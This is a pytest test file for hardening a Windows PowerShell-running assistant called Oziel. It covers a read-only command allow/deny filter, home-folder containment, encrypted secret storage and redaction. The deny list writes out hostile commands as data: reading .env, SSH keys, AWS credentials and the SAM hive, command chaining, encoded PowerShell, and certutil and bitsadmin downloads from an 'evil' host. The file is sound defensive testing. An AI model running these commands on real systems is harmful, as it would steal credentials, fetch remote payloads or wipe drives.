"""Security & policy tests for Oziel M0 hardening (F-01, F-06)."""
from pathlib import Path
from unittest.mock import patch

import pytest

from oziel import config, hands, secrets


# ---- F-01: _read_only() allow / deny matrix ----

@pytest.mark.parametrize("cmd", [
    # Verified AUDIT.md F-01 bypasses
    "get-content C:/Users/imman/GitHub/Oziel/.env",
    "get-content C:/Users/imman/.ssh/id_rsa",
    "get-childitem env:",
    "get-wmiobject win32_process | select-object commandline",
    r"dir c:\users\imman\.env",
    "get-service & calc",
    # Secret / Oziel config paths (forward/back slashes, quotes, variants)
    r"Get-Content C:\Users\imman\AppData\Roaming\Oziel\config.json",
    r'Get-Content "C:\Users\imman\AppData\Roaming\Oziel\secrets.dpapi"',
    "Get-Content '.env.local'",
    "Get-Content ./config.json",
    "Get-Content ~/.ssh/id_ed25519",
    "Get-Content C:/Users/me/.aws/credentials",
    "Get-Content C:/Users/me/app/server.pem",
    "Get-Content C:/Users/me/app/private.key",
    "Get-Item env:GEMINI_API_KEY",
    "Test-Path .env",
    "dir .ssh",
    "ls C:/Users/me/.gnupg",
    "Get-Content C:/Users/me/.netrc",
    "Get-Content C:/Users/me/secrets.json",
    r"Get-Content C:\Windows\System32\config\SAM",
    # Dangerous operators / shells / network / mutating cmdlets
    "get-service && calc",
    "get-service || calc",
    "get-date > out.txt",
    "echo $(whoami)",
    "Get-Date; cmd /c dir",
    "curl https://example.com",
    "wget https://example.com",
    "Invoke-WebRequest https://example.com",
    "Invoke-RestMethod https://example.com",
    "iwr https://example.com",
    "irm https://example.com",
    "iex 'get-date'",
    "Start-Process notepad",
    "powershell -enc abc123",
    "pwsh -Command whoami",
    "Get-Content file.txt | Out-File copy.txt",
    "Set-Content a.txt hi",
    "Remove-Item foo.txt",
    "New-Item foo.txt",
    "Copy-Item a b",
    "Move-Item a b",
    "Rename-Item a b",
    "Clear-Content a.txt",
    "Add-Content a.txt hi",
    "Export-Csv out.csv",
    "Write-Output hi",
    "Format-Volume -DriveLetter C",
    "Get-Credential",
    "Get-Secret gemini",
    "Get-CimInstance Win32_Process",
    "Get-Process -IncludeUserName",
    "[System.IO.File]::ReadAllText('foo.txt')",
    "certutil -urlcache -f http://evil",
    "bitsadmin /transfer job http://evil",
    "netsh advfirewall show allprofiles",
    "winget install --id Git.Git",
    "winget upgrade --all",
    "get-date\ncalc",
    "",
    "   ",
])
def test_read_only_blocks_dangerous_commands(cmd: str):
    assert hands._read_only(cmd) is False, f"expected blocked: {cmd!r}"


@pytest.mark.parametrize("cmd", [
    "Get-Date",
    "get-service | select-object Name, Status",
    "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10",
    "ipconfig",
    "hostname",
    "whoami",
    "systeminfo",
    "ping 1.1.1.1",
    "tasklist",
    "winget search git",
    "winget list",
    "winget show Python.Python.3.13",
    "winget --version",
    "dir C:/Users/imman/Documents",
    "Get-ChildItem C:/Users/imman/Downloads",
    "Get-NetIPAddress",
    "Measure-Object",
])
def test_read_only_allows_safe_commands(cmd: str):
    assert hands._read_only(cmd) is True, f"expected allowed: {cmd!r}"


# ---- F-06: HOME containment & sibling-prefix bypass ----

def test_assert_inside_home_blocks_sibling_prefix(tmp_path: Path):
    fake_home = tmp_path / "imman"
    sibling = tmp_path / "imman2" / "evil"
    fake_home.mkdir()
    sibling.mkdir(parents=True)
    with patch.object(hands, "HOME", fake_home):
        with pytest.raises(ValueError, match="outside your folders"):
            hands._assert_inside_home(sibling)


def test_assert_inside_home_blocks_appdata(tmp_path: Path):
    fake_home = tmp_path / "imman"
    appdata = fake_home / "AppData" / "Roaming" / "Oziel"
    appdata.mkdir(parents=True)
    with patch.object(hands, "HOME", fake_home):
        with pytest.raises(ValueError, match="app data is off limits"):
            hands._assert_inside_home(appdata)


def test_assert_inside_home_allows_nested_folder(tmp_path: Path):
    fake_home = tmp_path / "imman"
    docs = fake_home / "Documents" / "notes"
    docs.mkdir(parents=True)
    with patch.object(hands, "HOME", fake_home):
        assert hands._assert_inside_home(docs) == docs.resolve()


def test_make_folder_rejects_traversal_and_sibling_escape(tmp_path: Path):
    fake_home = tmp_path / "imman"
    docs = fake_home / "Documents"
    docs.mkdir(parents=True)
    h = object.__new__(hands.Hands)  # avoid spawning Start-menu scan thread
    with patch.object(hands, "HOME", fake_home), \
         patch.object(hands, "_known", return_value=docs):
        for bad in ("", ".", "..", "../imman2", "a/b", r"a\b"):
            with pytest.raises(ValueError):
                h.do_make_folder("documents", bad)
        res = h.do_make_folder("documents", "safe-dir")
        assert res["ok"] is True
        assert (docs / "safe-dir").is_dir()


# ---- F-01: DPAPI secrets, migration, atomic save & redaction ----

def test_secrets_round_trip_and_config_strips_plaintext(tmp_path: Path, monkeypatch):
    cfg_dir = tmp_path / "Oziel"
    monkeypatch.setattr(config, "CONFIG_DIR", cfg_dir)
    monkeypatch.setattr(config, "CONFIG_PATH", cfg_dir / "config.json")

    secrets.set_secret("gemini_api_key", "AIzaSyTestSecretKey1234567890abcdef")
    secrets.set_secret("confirm_phrase", "blue mango sunrise")

    assert secrets.get_secret("gemini_api_key") == "AIzaSyTestSecretKey1234567890abcdef"
    assert secrets.get_secret("confirm_phrase") == "blue mango sunrise"
    assert secrets.verify_phrase_exact("Blue   Mango  Sunrise") is True
    assert secrets.verify_phrase_exact("red apple") is False

    # Encrypted store on disk must never contain plaintext values.
    raw_store = (cfg_dir / "secrets.dpapi").read_text(encoding="utf-8")
    assert "AIzaSyTestSecretKey1234567890abcdef" not in raw_store
    assert "blue mango sunrise" not in raw_store

    # config.save() strips secret keys even if accidentally present.
    config.save({
        "user_name": "Emmanuel",
        "gemini_api_key": "AIzaSyShouldNotPersist0000000000",
        "confirm_phrase": "secret phrase",
        "api_key": "sk-shouldnotpersist1234567890",
    })
    raw_cfg = (cfg_dir / "config.json").read_text(encoding="utf-8")
    assert "AIzaSyShouldNotPersist" not in raw_cfg
    assert "secret phrase" not in raw_cfg
    assert "sk-shouldnotpersist" not in raw_cfg
    assert "Emmanuel" in raw_cfg


def test_config_migrates_legacy_plaintext_secrets(tmp_path: Path, monkeypatch):
    cfg_dir = tmp_path / "Oziel"
    cfg_dir.mkdir(parents=True)
    cfg_path = cfg_dir / "config.json"
    monkeypatch.setattr(config, "CONFIG_DIR", cfg_dir)
    monkeypatch.setattr(config, "CONFIG_PATH", cfg_path)

    cfg_path.write_text(
        '{"user_name": "Emmanuel", "gemini_api_key": "AIzaSyLegacyKey1234567890abcdef", '
        '"confirm_phrase": "cobalt river", "voice": "Charon"}',
        encoding="utf-8",
    )

    loaded = config.load()
    assert loaded["user_name"] == "Emmanuel"
    assert "gemini_api_key" not in loaded
    assert "confirm_phrase" not in loaded
    assert secrets.get_secret("gemini_api_key") == "AIzaSyLegacyKey1234567890abcdef"
    assert secrets.get_secret("confirm_phrase") == "cobalt river"

    raw_after = cfg_path.read_text(encoding="utf-8")
    assert "AIzaSyLegacyKey" not in raw_after
    assert "cobalt river" not in raw_after


def test_redact_strips_patterns_and_active_secrets(tmp_path: Path, monkeypatch):
    cfg_dir = tmp_path / "Oziel"
    monkeypatch.setattr(config, "CONFIG_DIR", cfg_dir)
    monkeypatch.setattr(config, "CONFIG_PATH", cfg_dir / "config.json")
    secrets.set_secret("confirm_phrase", "golden heron")

    sample = (
        "key=AIzaSyAbCdEfGhIjKlMnOpQrStUvWxYz12\n"
        "openai=sk-proj1234567890abcdefghij12345\n"
        "aws=AKIAIOSFODNN7EXAMPLE\n"
        "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\n"
        "PASSWORD=supersecretpassword\n"
        "phrase was golden heron\n"
    )
    redacted = secrets.redact(sample)
    assert "AIzaSyAbCdEf" not in redacted
    assert "sk-proj123456" not in redacted
    assert "AKIAIOSFODNN7EXAMPLE" not in redacted
    assert "eyJhbGciOiJIUzI1Ni" not in redacted
    assert "supersecretpassword" not in redacted
    assert "golden heron" not in redacted


def test_run_command_redacts_stdout_and_stderr(tmp_path: Path, monkeypatch):
    cfg_dir = tmp_path / "Oziel"
    monkeypatch.setattr(config, "CONFIG_DIR", cfg_dir)
    monkeypatch.setattr(config, "CONFIG_PATH", cfg_dir / "config.json")
    secrets.set_secret("confirm_phrase", "silver cedar")

    h = object.__new__(hands.Hands)

    class FakeProc:
        returncode = 1
        stdout = "found AIzaSy1234567890abcdefghijklmnopqrst"
        stderr = "bad token silver cedar"

    with patch.object(hands, "_ps", return_value=FakeProc()):
        res = h.do_run_command("Write-Output test", confirmed=True)
    assert "AIzaSy1234567890" not in res["output"]
    assert "silver cedar" not in res["errors"]
